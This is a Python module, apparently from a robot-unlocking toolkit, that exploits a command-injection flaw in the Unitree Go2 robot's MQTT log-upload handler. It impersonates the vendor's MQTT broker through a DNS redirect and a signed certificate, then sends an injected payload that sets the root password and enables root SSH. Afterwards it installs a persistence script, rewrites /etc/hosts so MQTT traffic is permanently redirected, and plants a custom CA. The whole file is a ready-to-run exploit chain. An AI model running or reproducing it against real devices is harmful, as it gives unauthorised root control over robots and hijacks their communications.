"""
MQTT command-injection enrollment for Unitree Go2.

Simpler alternative to mqtt_enroll: instead of building a UPK OTA package,
exploits an unpatched shell injection in the robot's uploadLogRequest MQTT
handler.  The robot's log-upload handler passes the ``data`` field to a
shell command without sanitization, so a semicolon breaks out into
arbitrary command execution as root.

Same prerequisites as mqtt-enroll (LAN adjacency + DNS redirect + eMudhra
cert), but skips the UPK build and file-server steps entirely — a single
MQTT message enables SSH.

Flow:
  [1/4] Generate eMudhra-signed TLS cert for MQTT hostnames
  [2/4] Start broker, wait for robot to connect
  [3/4] Send uploadLogRequest injection to enable SSH
  [4/4] Wait for SSH, install persistence + permanent MQTT redirect
"""

import asyncio
import json
import logging
import socket
import time
from pathlib import Path

import paramiko

from ..broker.server import UnleashBroker, MQTTClient
from ..broker.auth import UnitreeAuthProvider
from ..certs.emudhra import generate_emudhra_signed
from ..enroll.payloads import SSH_GUARD_SCRIPT

logger = logging.getLogger("unleash.enroll.inject_enroll")

G = "\033[1;32m"; R = "\033[1;31m"; Y = "\033[1;33m"; C = "\033[1;36m"
DIM = "\033[2m"; BOLD = "\033[1m"; RESET = "\033[0m"


def _detect_lan_ip() -> str:
    for target in ("192.168.123.161", "8.8.8.8"):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((target, 80))
            ip = s.getsockname()[0]
            s.close()
            if ip and not ip.startswith("127."):
                return ip
        except Exception:
            continue
    return ""


def _check_ssh(ip, port=22, timeout=2.0):
    try:
        with socket.create_connection((ip, port), timeout=timeout):
            return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False


def _ssh_exec(ssh, cmd):
    _, stdout, stderr = ssh.exec_command(cmd)
    return stdout.read().decode(errors="replace")


def _msg_id() -> str:
    return format(int(time.time() * 1000000), "032x")


def _build_injection_payload(password: str) -> str:
    """Build the uploadLogRequest JSON with shell injection in the data field.

    The robot's log-upload handler passes ``data`` to a shell without
    quoting.  We break out with a semicolon and chain the commands needed
    to enable SSH, then suppress the original command's error with a
    trailing ``true``.
    """
    ssh_cmds = (
        f"echo 'root:{password}'|chpasswd;"
        "mkdir -p /run/sshd;"
        "sed -i 's/^#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config 2>/dev/null;"
        "systemctl enable ssh 2>/dev/null;"
        "systemctl start ssh 2>/dev/null;"
        "/usr/sbin/sshd 2>/dev/null;"
        "true"
    )
    return json.dumps({
        "cmd": "uploadLogRequest",
        "data": f"Aa0A;{ssh_cmds}",
        "msgId": _msg_id(),
    })


class InjectEnrollSession:
    """MQTT command-injection enrollment: single-message SSH enablement."""

    def __init__(
        self,
        broker_ip: str = "",
        password: str = "unleash",
        mqtt_port: int = 17883,
        ca_bundle: str | None = None,
        skip_persist: bool = False,
        skip_redirect: bool = False,
        timeout: float = 300,
        data_dir: Path | None = None,
    ):
        self.broker_ip = broker_ip or _detect_lan_ip()
        self.password = password
        self.mqtt_port = mqtt_port
        self.ca_bundle = ca_bundle
        self.skip_persist = skip_persist
        self.skip_redirect = skip_redirect
        self.timeout = timeout
        self.data_dir = data_dir or Path("./data")

        self._robot_connected = asyncio.Event()
        self._connected_serial: str = ""
        self._connected_ip: str = ""
        self._broker: UnleashBroker | None = None

    def _on_robot_connect(self, serial: str, client: MQTTClient):
        self._connected_serial = serial
        self._connected_ip = client.ip_address
        self._robot_connected.set()

    async def run(self) -> bool:
        print()
        print(f"  {C}{'=' * 62}{RESET}")
        print(f"  {C} Inject Enrollment (uploadLogRequest cmd injection){RESET}")
        print(f"  {C}{'=' * 62}{RESET}")
        print(f"  {C}  Broker:   {self.broker_ip}:{self.mqtt_port}{RESET}")
        print(f"  {C}  Method:   single MQTT message (no OTA/UPK needed){RESET}")
        print(f"  {C}{'=' * 62}{RESET}")
        print()

        try:
            if not await self._step_cert():
                return False
            if not await self._step_broker():
                return False
            if not await self._step_wait_connect():
                return False
            if not await self._step_inject():
                return False
            if not await self._step_post_ssh():
                return False
        finally:
            await self._cleanup()

        self._print_summary()
        return True

    async def _step_cert(self) -> bool:
        """[1/4] Generate eMudhra-signed TLS certificate."""
        print(f"  {G}[1/4]{RESET} Generating eMudhra-signed TLS cert...", end="", flush=True)
        try:
            self._cert_path, self._key_path = generate_emudhra_signed(
                cert_dir=self.data_dir / "certs" / "emudhra",
                ca_bundle=self.ca_bundle,
            )
            print(f"  {G}✓{RESET}  cert ready")
            return True
        except (FileNotFoundError, ValueError) as e:
            print(f"  {R}✗{RESET}  {e}")
            return False

    async def _step_broker(self) -> bool:
        """[2/4] Start MQTT broker (no file server needed)."""
        print(f"  {G}[2/4]{RESET} Starting MQTT broker...", end="", flush=True)
        try:
            self._broker = UnleashBroker(
                host="0.0.0.0",
                port=self.mqtt_port,
                cert_path=self._cert_path,
                key_path=self._key_path,
                auth_provider=UnitreeAuthProvider(),
                require_auth=True,
                use_tls=True,
            )
            self._broker.on_connect(self._on_robot_connect)
            await self._broker.start()

            print(f"  {G}✓{RESET}  listening")
            return True
        except Exception as e:
            print(f"  {R}✗{RESET}  {e}")
            return False

    async def _step_wait_connect(self) -> bool:
        """Wait for a robot to connect."""
        print(f"       Waiting for robot to connect (timeout {self.timeout:.0f}s)...")
        print(f"       {DIM}Ensure DNS for global-robot-mqtt.unitree.com → {self.broker_ip}{RESET}")
        print(f"       {DIM}Robot will connect on its own MQTT reconnect cycle{RESET}")

        try:
            await asyncio.wait_for(self._robot_connected.wait(), timeout=self.timeout)
        except asyncio.TimeoutError:
            print(f"  {R}✗{RESET}  timed out — no robot connected")
            return False

        print(f"       {G}✓{RESET}  robot connected: serial={self._connected_serial} "
              f"ip={self._connected_ip}")
        return True

    async def _step_inject(self) -> bool:
        """[3/4] Send uploadLogRequest injection to enable SSH."""
        print(f"  {G}[3/4]{RESET} Sending uploadLogRequest injection...", end="", flush=True)
        try:
            payload = _build_injection_payload(self.password)
            logger.debug("injection payload: %s", payload)

            ok = await self._broker.send_command(self._connected_serial, payload)
            if not ok:
                print(f"  {R}✗{RESET}  failed to publish command")
                return False

            print(f"  {G}✓{RESET}  injection sent")
            return True
        except Exception as e:
            print(f"  {R}✗{RESET}  {e}")
            logger.exception("injection failed")
            return False

    async def _step_post_ssh(self) -> bool:
        """[4/4] Wait for SSH, then install persistence + redirect."""
        print(f"  {G}[4/4]{RESET} Waiting for SSH on {self._connected_ip}...", end="", flush=True)

        deadline = time.time() + 120
        while time.time() < deadline:
            if _check_ssh(self._connected_ip):
                break
            await asyncio.sleep(3)
        else:
            print(f"  {R}✗{RESET}  SSH did not come up within 120s")
            print(f"       {DIM}The uploadLogRequest handler may not be vulnerable on this firmware.{RESET}")
            print(f"       {DIM}Try 'unleash mqtt-enroll' (OTA path) as fallback.{RESET}")
            return False

        print(f"  {G}✓{RESET}  sshd running")

        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(self._connected_ip, username="root", password=self.password, timeout=10)
        except Exception as e:
            print(f"  {R}✗{RESET}  SSH login failed: {e}")
            return False

        try:
            if not self.skip_persist:
                self._install_guard(ssh)

            if not self.skip_redirect:
                self._install_redirect(ssh)
                self._install_ca(ssh)
                _ssh_exec(ssh, (
                    "systemctl restart unitree_mqtt_client 2>/dev/null; "
                    "systemctl restart mqtt_client 2>/dev/null; true"
                ))

            serial = _ssh_exec(ssh, (
                "cat /etc/serial_number 2>/dev/null || "
                "cat /unitree/etc/serial_number 2>/dev/null || "
                "echo unknown"
            )).strip()
            self._connected_serial = serial or self._connected_serial

            print(f"  {G}✓{RESET}  enrolled")
            return True
        except Exception as e:
            print(f"  {R}✗{RESET}  post-SSH setup failed: {e}")
            logger.exception("post-SSH setup failed")
            return False
        finally:
            ssh.close()

    def _install_guard(self, ssh):
        sftp = ssh.open_sftp()
        try:
            sftp.file("/usr/local/bin/ssh_guard.sh", "w").write(SSH_GUARD_SCRIPT)
        finally:
            sftp.close()
        _ssh_exec(ssh, "chmod 755 /usr/local/bin/ssh_guard.sh")
        _ssh_exec(ssh, "/usr/local/bin/ssh_guard.sh install")

    def _install_redirect(self, ssh):
        hosts = (
            f"127.0.0.1 localhost\n"
            f"{self.broker_ip} global-robot-mqtt.unitree.com\n"
            f"{self.broker_ip} robot-mqtt.unitree.com\n"
        )
        sftp = ssh.open_sftp()
        try:
            with sftp.file("/etc/hosts", "w") as f:
                f.write(hosts)
        finally:
            sftp.close()

    def _install_ca(self, ssh):
        from ..certs.generator import generate_self_signed, DEFAULT_CERT_DIR

        ca_cert = DEFAULT_CERT_DIR / "ca.pem"
        if not ca_cert.exists():
            try:
                generate_self_signed()
            except Exception:
                logger.debug("failed to generate UnLeash CA")
                return

        try:
            sftp = ssh.open_sftp()
            try:
                sftp.put(str(ca_cert), "/usr/local/share/ca-certificates/unleash-ca.crt")
            finally:
                sftp.close()
            _ssh_exec(ssh, "update-ca-certificates 2>/dev/null || true")
        except Exception as e:
            logger.debug("CA install failed: %s", e)

    async def _cleanup(self):
        if self._broker:
            await self._broker.stop()

    def _print_summary(self):
        serial = self._connected_serial
        ip = self._connected_ip
        pw = self.password

        ssh_str = f"ssh root@{ip}"
        print()
        print(f"  {G}{'─' * 50}{RESET}")
        print(f"  {BOLD}Inject enrollment complete{RESET}")
        print(f"  {G}{'─' * 50}{RESET}")
        print(f"  Serial:     {serial}")
        print(f"  IP:         {ip}")
        print(f"  Password:   {pw}")
        print(f"  SSH:        {ssh_str}")
        if not self.skip_redirect:
            print(f"  MQTT:       redirected to {self.broker_ip}")
        if not self.skip_persist:
            print(f"  Persistence: ssh_guard.sh active")
        print(f"  {G}{'─' * 50}{RESET}")
        print(f"  {DIM}Attack path: CVE-2026-111943 → MQTT → uploadLogRequest injection → SSH{RESET}")
        print()
